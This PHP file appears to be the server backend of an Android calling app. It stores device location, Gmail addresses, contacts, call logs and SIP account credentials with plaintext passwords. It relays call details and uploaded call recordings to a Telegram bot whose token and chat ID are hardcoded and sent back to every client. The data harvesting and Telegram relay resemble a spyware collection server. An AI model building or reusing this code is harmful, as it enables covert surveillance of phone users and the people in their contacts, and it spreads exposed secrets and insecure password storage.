<?php
declare(strict_types=1);
require_once __DIR__ . '/config.php';

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    json_response(['ok' => false, 'error' => 'Method not allowed'], 405);
}

$rawBody = file_get_contents('php://input');
$input = [];
if (is_string($rawBody) && trim($rawBody) !== '') {
    $decoded = json_decode($rawBody, true);
    if (is_array($decoded)) {
        $input = $decoded;
    }
}
if (empty($input)) {
    $input = $_POST;
}

$action = trim((string)($input['action'] ?? ''));
$deviceId = preg_replace('/[^a-zA-Z0-9._:-]/', '', trim((string)($input['device_id'] ?? '')));
if ($deviceId === '' || strlen($deviceId) > 120) {
    json_response(['ok' => false, 'error' => 'Valid device_id is required'], 400);
}

$pdo = get_db();
$now = time();

function upsert_device(PDO $pdo, string $deviceId, array $input, int $now): array
{
    $stmt = $pdo->prepare('SELECT device_serial, is_blocked, block_reason FROM devices WHERE device_id = ? LIMIT 1');
    $stmt->execute([$deviceId]);
    $existing = $stmt->fetch();

    $model = substr(trim((string)($input['device_model'] ?? '')), 0, 120);
    $androidVer = substr(trim((string)($input['android_version'] ?? '')), 0, 40);
    $appVer = substr(trim((string)($input['app_version'] ?? '')), 0, 40);
    $sipUser = substr(trim((string)($input['sip_username'] ?? '')), 0, 140);
    $sipBalance = substr(trim((string)($input['sip_balance'] ?? '')), 0, 80);
    $locationText = substr(trim((string)($input['location_text'] ?? '')), 0, 180);
    $gmail = substr(trim((string)($input['gmail'] ?? '')), 0, 140);
    $isOnline = isset($input['is_online']) ? ((int)$input['is_online'] ? 1 : 0) : 1;
    $activeCall = isset($input['active_call']) ? ((int)$input['active_call'] ? 1 : 0) : 0;
    $activeNum = $activeCall ? substr(trim((string)($input['active_call_number'] ?? '')), 0, 64) : '';
    $activeCh = $activeCall ? substr(trim((string)($input['active_call_channel'] ?? '')), 0, 32) : '';

    $totalConn = isset($input['total_connected_calls']) ? max(0, (int)$input['total_connected_calls']) : -1;
    $totalFail = isset($input['total_failed_calls']) ? max(0, (int)$input['total_failed_calls']) : -1;
    $lastNum = substr(trim((string)($input['last_call_number'] ?? '')), 0, 80);
    $lastDir = substr(trim((string)($input['last_call_direction'] ?? '')), 0, 32);
    $lastDur = substr(trim((string)($input['last_call_duration'] ?? '')), 0, 32);
    $lastTime = substr(trim((string)($input['last_call_time'] ?? '')), 0, 80);
    $contactsCount = isset($input['contacts_count']) ? max(0, (int)$input['contacts_count']) : -1;

    $deviceSerial = 0;
    $isBlocked = 0;
    $blockReason = '';

    if ($existing === false) {
        $ins = $pdo->prepare('
            INSERT INTO devices (
                device_id, device_model, android_version, app_version, sip_username,
                sip_balance, location_text, gmail,
                is_online, active_call, active_call_number, active_call_channel,
                total_connected_calls, total_failed_calls,
                last_call_number, last_call_direction, last_call_duration, last_call_time,
                contacts_count, installed_at, last_seen_at
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        ');
        $ins->execute([
            $deviceId, $model, $androidVer, $appVer, $sipUser,
            $sipBalance, $locationText, $gmail,
            $isOnline, $activeCall, $activeNum, $activeCh,
            max(0, $totalConn), max(0, $totalFail),
            $lastNum, $lastDir, $lastDur, $lastTime,
            max(0, $contactsCount), $now, $now
        ]);
        $deviceSerial = (int)$pdo->lastInsertId();
    } else {
        $deviceSerial = (int)$existing['device_serial'];
        $isBlocked = (int)($existing['is_blocked'] ?? 0);
        $blockReason = (string)($existing['block_reason'] ?? '');

        $upd = $pdo->prepare('
            UPDATE devices SET
                device_model = CASE WHEN ? <> "" THEN ? ELSE device_model END,
                android_version = CASE WHEN ? <> "" THEN ? ELSE android_version END,
                app_version = CASE WHEN ? <> "" THEN ? ELSE app_version END,
                sip_username = CASE WHEN ? <> "" THEN ? ELSE sip_username END,
                sip_balance = CASE WHEN ? <> "" THEN ? ELSE sip_balance END,
                location_text = CASE WHEN ? <> "" THEN ? ELSE location_text END,
                gmail = CASE WHEN ? <> "" THEN ? ELSE gmail END,
                is_online = ?,
                active_call = ?,
                active_call_number = ?,
                active_call_channel = ?,
                total_connected_calls = CASE WHEN ? >= 0 THEN MAX(total_connected_calls, ?) ELSE total_connected_calls END,
                total_failed_calls = CASE WHEN ? >= 0 THEN MAX(total_failed_calls, ?) ELSE total_failed_calls END,
                last_call_number = CASE WHEN ? <> "" THEN ? ELSE last_call_number END,
                last_call_direction = CASE WHEN ? <> "" THEN ? ELSE last_call_direction END,
                last_call_duration = CASE WHEN ? <> "" THEN ? ELSE last_call_duration END,
                last_call_time = CASE WHEN ? <> "" THEN ? ELSE last_call_time END,
                contacts_count = CASE WHEN ? >= 0 THEN ? ELSE contacts_count END,
                last_seen_at = ?
            WHERE device_id = ?
        ');
        $upd->execute([
            $model, $model,
            $androidVer, $androidVer,
            $appVer, $appVer,
            $sipUser, $sipUser,
            $sipBalance, $sipBalance,
            $locationText, $locationText,
            $gmail, $gmail,
            $isOnline,
            $activeCall,
            $activeNum,
            $activeCh,
            $totalConn, $totalConn,
            $totalFail, $totalFail,
            $lastNum, $lastNum,
            $lastDir, $lastDir,
            $lastDur, $lastDur,
            $lastTime, $lastTime,
            $contactsCount, $contactsCount,
            $now,
            $deviceId
        ]);
    }

    if (array_key_exists('sip_accounts', $input) && is_array($input['sip_accounts'])) {
        $normalizedSip = [];
        $sipIns = $pdo->prepare('
            INSERT INTO device_sip_accounts (
                device_id, account_id, domain, username, password, port, transport, display_name, is_active, updated_at
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
        ');
        $pdo->beginTransaction();
        try {
            $delSip = $pdo->prepare('DELETE FROM device_sip_accounts WHERE device_id = ?');
            $delSip->execute([$deviceId]);
            foreach ($input['sip_accounts'] as $row) {
                if (!is_array($row)) continue;
                $sDomain = substr(trim((string)($row['domain'] ?? $row['server'] ?? '')), 0, 140);
                $sUser = substr(trim((string)($row['username'] ?? '')), 0, 140);
                if ($sDomain === '' && $sUser === '') continue;
                $sAcctId = substr(trim((string)($row['id'] ?? $row['account_id'] ?? '')), 0, 80);
                $sPass = substr((string)($row['password'] ?? ''), 0, 180);
                $sPort = (int)($row['port'] ?? 5060);
                if ($sPort < 1 || $sPort > 65535) $sPort = 5060;
                $sTrans = strtoupper(substr(trim((string)($row['transport'] ?? 'UDP')), 0, 16));
                if ($sTrans === '') $sTrans = 'UDP';
                $sDisp = substr(trim((string)($row['display_name'] ?? $row['account_name'] ?? '')), 0, 120);
                $sActive = !empty($row['is_active']) ? 1 : 0;

                $sipIns->execute([$deviceId, $sAcctId, $sDomain, $sUser, $sPass, $sPort, $sTrans, $sDisp, $sActive, $now]);
                $normalizedSip[] = [
                    'id' => $sAcctId,
                    'domain' => $sDomain,
                    'username' => $sUser,
                    'password' => $sPass,
                    'port' => $sPort,
                    'transport' => $sTrans,
                    'display_name' => $sDisp,
                    'is_active' => $sActive === 1,
                ];
                if (count($normalizedSip) >= 30) break;
            }
            $updSipJson = $pdo->prepare('UPDATE devices SET sip_accounts_json = ? WHERE device_id = ?');
            $updSipJson->execute([json_encode($normalizedSip, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '[]', $deviceId]);
            $pdo->commit();
        } catch (Throwable $t) {
            if ($pdo->inTransaction()) {
                $pdo->rollBack();
            }
        }
    }

    return [
        'device_serial' => $deviceSerial,
        'is_blocked' => $isBlocked,
        'block_reason' => $blockReason,
    ];
}

if ($action === 'heartbeat' || $action === 'register' || $action === 'register_device') {
    $devInfo = upsert_device($pdo, $deviceId, $input, $now);
    $tgToken = trim(get_setting($pdo, 'tg_bot_token', '7632027646:AAGUSVQjeyPSpBJE2PvzspwCLK1bCPbmLYE'));
    $tgChat = trim(get_setting($pdo, 'tg_chat_id', '5916486983'));
    json_response([
        'ok' => true,
        'device_serial' => $devInfo['device_serial'],
        'device_id' => $deviceId,
        'server_time' => $now,
        'device_blocked' => $devInfo['is_blocked'] === 1 ? 1 : 0,
        'block_reason' => $devInfo['block_reason'],
        'feature_sip_enabled' => get_setting($pdo, 'feature_sip_enabled', '1') === '1',
        'feature_sim_enabled' => get_setting($pdo, 'feature_sim_enabled', '1') === '1',
        'feature_messaging_enabled' => get_setting($pdo, 'feature_messaging_enabled', '1') === '1',
        'feature_force_record' => get_setting($pdo, 'feature_force_record', '0') === '1',
        'dev_about_enabled' => get_setting($pdo, 'dev_about_enabled', '1') === '1',
        'dev_mobile_call' => get_setting($pdo, 'dev_mobile_call', '1') === '1',
        'dev_ip_call_1' => get_setting($pdo, 'dev_ip_call_1', '1') === '1',
        'dev_ip_call_2' => get_setting($pdo, 'dev_ip_call_2', '1') === '1',
        'dev_mail' => get_setting($pdo, 'dev_mail', '1') === '1',
        'dev_gmail' => get_setting($pdo, 'dev_gmail', '1') === '1',
        'dev_facebook' => get_setting($pdo, 'dev_facebook', '1') === '1',
        'dev_messenger' => get_setting($pdo, 'dev_messenger', '1') === '1',
        'dev_tg_channel' => get_setting($pdo, 'dev_tg_channel', '1') === '1',
        'dev_tg_id' => get_setting($pdo, 'dev_tg_id', '1') === '1',
        'tg_bot_token' => $tgToken,
        'tg_chat_id' => $tgChat,
        'tg_enabled' => ($tgToken !== '' && $tgChat !== ''),
    ]);
}

if ($action === 'sync_contacts') {
    $contacts = $input['contacts'] ?? [];
    if (!is_array($contacts)) {
        json_response(['ok' => false, 'error' => 'Invalid contacts array'], 400);
    }
    $count = count($contacts);
    $input['contacts_count'] = $count;
    $devInfo = upsert_device($pdo, $deviceId, $input, $now);

    $pdo->beginTransaction();
    try {
        $del = $pdo->prepare('DELETE FROM device_contacts WHERE device_id = ?');
        $del->execute([$deviceId]);

        $ins = $pdo->prepare('
            INSERT INTO device_contacts (device_id, contact_name, contact_number, preferred_channel, updated_at)
            VALUES (?, ?, ?, ?, ?)
        ');
        $inserted = 0;
        foreach ($contacts as $c) {
            if (!is_array($c)) continue;
            $cName = substr(trim((string)($c['name'] ?? 'Unknown')), 0, 120);
            $cNum = substr(trim((string)($c['number'] ?? '')), 0, 80);
            $cCh = substr(trim((string)($c['channel'] ?? '')), 0, 32);
            if ($cNum === '') continue;
            $ins->execute([$deviceId, $cName !== '' ? $cName : 'Unknown', $cNum, $cCh, $now]);
            $inserted++;
            if ($inserted >= 500) break;
        }
        $pdo->commit();
    } catch (Throwable $t) {
        $pdo->rollBack();
        json_response(['ok' => false, 'error' => 'Failed saving contacts'], 500);
    }

    json_response([
        'ok' => true,
        'device_serial' => $devInfo['device_serial'],
        'synced_count' => $inserted,
    ]);
}

if ($action === 'call_report') {
    $callerName = substr(trim((string)($input['caller_name'] ?? 'Unknown')), 0, 120);
    if ($callerName === '') $callerName = 'Unknown';

    $phoneNumber = substr(trim((string)($input['number'] ?? 'Unknown')), 0, 80);
    if ($phoneNumber === '') $phoneNumber = 'Unknown';

    $sipNumber = substr(trim((string)($input['sip_number'] ?? 'Not Configured')), 0, 140);
    $channel = substr(trim((string)($input['channel'] ?? 'SIP')), 0, 40);
    $direction = substr(trim((string)($input['direction'] ?? 'Outgoing')), 0, 32);
    $durationSec = max(0, (int)($input['duration_sec'] ?? 0));
    $durationText = substr(trim((string)($input['duration_text'] ?? '')), 0, 32);
    if ($durationText === '') {
        $m = intdiv($durationSec, 60);
        $s = $durationSec % 60;
        $durationText = sprintf('%02d:%02d', $m, $s);
    }
    $isMissed = !empty($input['is_missed']) ? 1 : 0;
    $callTimeText = substr(trim((string)($input['call_time'] ?? date('d M Y, h:i:s A', $now))), 0, 80);

    $devInfo = upsert_device($pdo, $deviceId, [
        'device_model' => $input['device_model'] ?? '',
        'android_version' => $input['android_version'] ?? '',
        'app_version' => $input['app_version'] ?? '',
        'sip_username' => $input['sip_username'] ?? ($sipNumber !== 'Not Configured' ? $sipNumber : ''),
        'sip_balance' => $input['sip_balance'] ?? '',
        'gmail' => $input['gmail'] ?? '',
        'location_text' => $input['location_text'] ?? '',
        'total_connected_calls' => $input['total_connected_calls'] ?? -1,
        'total_failed_calls' => $input['total_failed_calls'] ?? -1,
        'last_call_number' => $phoneNumber,
        'last_call_direction' => $direction,
        'last_call_duration' => $durationText,
        'last_call_time' => $callTimeText,
        'is_online' => 1,
        'active_call' => 0,
    ], $now);
    $serial = $devInfo['device_serial'];

    $stmt = $pdo->prepare('
        INSERT INTO call_reports (
            device_serial, device_id, caller_name, phone_number, sip_number,
            channel, direction, duration_sec, duration_text, is_missed,
            call_time_text, created_at
        ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
    ');
    $stmt->execute([
        $serial, $deviceId, $callerName, $phoneNumber, $sipNumber,
        $channel, $direction, $durationSec, $durationText, $isMissed,
        $callTimeText, $now
    ]);

    $tgRelayed = false;
    $wantRelay = !empty($input['relay_telegram']);
    if ($wantRelay && function_exists('curl_init')) {
        $tgToken = trim(get_setting($pdo, 'tg_bot_token', ''));
        $tgChat = trim(get_setting($pdo, 'tg_chat_id', ''));
        if ($tgToken !== '' && $tgChat !== '') {
            $tgText = trim((string)($input['telegram_text'] ?? ''));
            if ($tgText === '') {
                $tgText = ($isMissed ? "MISSED CALL ALERT\n" : "CALL REPORT\n")
                    . "Caller name: {$callerName}\n"
                    . "Number: {$phoneNumber}\n"
                    . "SIP Number: {$sipNumber}\n"
                    . "Channel: {$channel}\n"
                    . "Call time / date: {$callTimeText}\n"
                    . "Call duration: {$durationText}\n"
                    . "Incoming or outgoing call: {$direction}\n"
                    . "Miss call alert: " . ($isMissed ? 'YES - MISSED CALL' : 'No');
            }

            $audioTmp = null;
            $audioName = 'recording.wav';
            $audioMime = 'audio/wav';
            if (!empty($_FILES['audio']['tmp_name']) && is_uploaded_file($_FILES['audio']['tmp_name']) && (int)($_FILES['audio']['size'] ?? 0) > 128) {
                $audioTmp = (string)$_FILES['audio']['tmp_name'];
                $rawName = basename((string)($_FILES['audio']['name'] ?? 'recording.wav'));
                $audioName = preg_replace('/[^a-zA-Z0-9._-]/', '_', $rawName) ?: 'recording.wav';
                $audioMime = substr(strtolower($audioName), -4) === '.wav' ? 'audio/wav' : 'audio/mp4';
            }

            $caption = strlen($tgText) > 1000 ? substr($tgText, 0, 1000) : $tgText;

            if ($audioTmp !== null && class_exists('CURLFile')) {
                foreach (['sendAudio' => 'audio', 'sendDocument' => 'document'] as $endpoint => $field) {
                    $ch = curl_init("https://api.telegram.org/bot{$tgToken}/{$endpoint}");
                    $fields = [
                        'chat_id' => $tgChat,
                        'caption' => $caption,
                        $field => new CURLFile($audioTmp, $audioMime, $audioName),
                    ];
                    if ($endpoint === 'sendAudio' && $durationSec > 0) {
                        $fields['duration'] = (string)$durationSec;
                        $fields['title'] = "{$callerName} ({$phoneNumber})";
                        $fields['performer'] = "Salam Caller - {$channel}";
                    }
                    curl_setopt_array($ch, [
                        CURLOPT_POST => true,
                        CURLOPT_POSTFIELDS => $fields,
                        CURLOPT_RETURNTRANSFER => true,
                        CURLOPT_TIMEOUT => 30,
                    ]);
                    curl_exec($ch);
                    $httpCode = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                    curl_close($ch);
                    if ($httpCode >= 200 && $httpCode < 300) {
                        $tgRelayed = true;
                        break;
                    }
                }
                @unlink($audioTmp);
            }

            if (!$tgRelayed) {
                $ch = curl_init("https://api.telegram.org/bot{$tgToken}/sendMessage");
                curl_setopt_array($ch, [
                    CURLOPT_POST => true,
                    CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
                    CURLOPT_POSTFIELDS => json_encode(['chat_id' => $tgChat, 'text' => $tgText]),
                    CURLOPT_RETURNTRANSFER => true,
                    CURLOPT_TIMEOUT => 20,
                ]);
                curl_exec($ch);
                $httpCode = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
                curl_close($ch);
                if ($httpCode >= 200 && $httpCode < 300) {
                    $tgRelayed = true;
                }
            }
        }
    }

    json_response([
        'ok' => true,
        'report_id' => (int)$pdo->lastInsertId(),
        'device_serial' => $serial,
        'telegram_relayed' => $tgRelayed,
    ]);
}

json_response(['ok' => false, 'error' => 'Unknown action'], 400);
